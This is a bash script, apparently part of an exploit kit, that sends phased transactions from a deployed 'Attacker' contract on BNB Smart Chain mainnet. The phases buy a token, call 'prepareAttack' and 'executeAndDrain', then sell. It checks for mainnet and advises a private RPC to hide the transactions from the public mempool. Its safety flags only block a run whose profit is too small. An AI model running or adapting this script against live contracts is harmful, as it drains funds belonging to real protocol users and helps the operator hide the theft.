#!/usr/bin/env bash
# EX-13 guarded BSC submit helper. Default DRY-RUN. Requires RPC_URL; PRIVATE_KEY only for broadcast.
# Phase selectors rely on the deployed Attacker contract from Attacker.sol.
# Live broadcast also requires CONFIRM_EXECUTE=yes and ACK_BELOW_5USD=yes.
# NO-GO at current state: do not broadcast without explicit written acceptance of sub-$5 outcome.
set -euo pipefail
MODE="${1:---dry-run}"
: "${RPC_URL:?set RPC_URL}"
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[ "$CHAIN_ID" = "56" ] || { echo "ABORT: chain id $CHAIN_ID != 56"; exit 3; }
PHASE="${PHASE:-DEPLOY_BUY}"
: "${ATTACKER_ADDRESS:?set ATTACKER_ADDRESS after deploying Attacker.sol (phase DEPLOY_BUY uses forge script)}"
if [ "$MODE" != "--broadcast" ]; then
  echo "DRY-RUN preflight only (no tx sent). phase=$PHASE attacker=$ATTACKER_ADDRESS"
  cast codesize "$ATTACKER_ADDRESS" --rpc-url "$RPC_URL"
  echo "Use run.sh --dry-run to simulate the full Foundry phase; live net ~\$0.20 < \$5 NO-GO."
  exit 0
fi
[ "${CONFIRM_EXECUTE:-}" = "yes" ] || { echo "ABORT: set CONFIRM_EXECUTE=yes"; exit 4; }
[ "${ACK_BELOW_5USD:-}" = "yes" ] || { echo "ABORT: set ACK_BELOW_5USD=yes (NO-GO guard)"; exit 5; }
: "${PRIVATE_KEY:?set PRIVATE_KEY or use SIGNED_TX}"
echo "WARNING: public BSC mempool is validator-visible; use bloXroute BSC BDN/private RPC as RPC_URL where possible."
case "$PHASE" in
  BUY) DATA="$(cast calldata 'buyPact(uint256)' "${BUY_WBNB_WEI:-30000000000000000}")";;
  PROPOSE) DATA="$(cast calldata 'prepareAttack(uint256)' 7600000000000000000000000)";;
  EXECUTE) DATA="$(cast calldata 'executeAndDrain()')";;
  SELL) DATA="$(cast calldata 'sellAllPact()')";;
  *) echo "ABORT: unsupported PHASE for submit.sh (use run.sh for DEPLOY_BUY)"; exit 2;;
esac
cast send "$ATTACKER_ADDRESS" --data "$DATA" --private-key "$PRIVATE_KEY" --rpc-url "$RPC_URL"
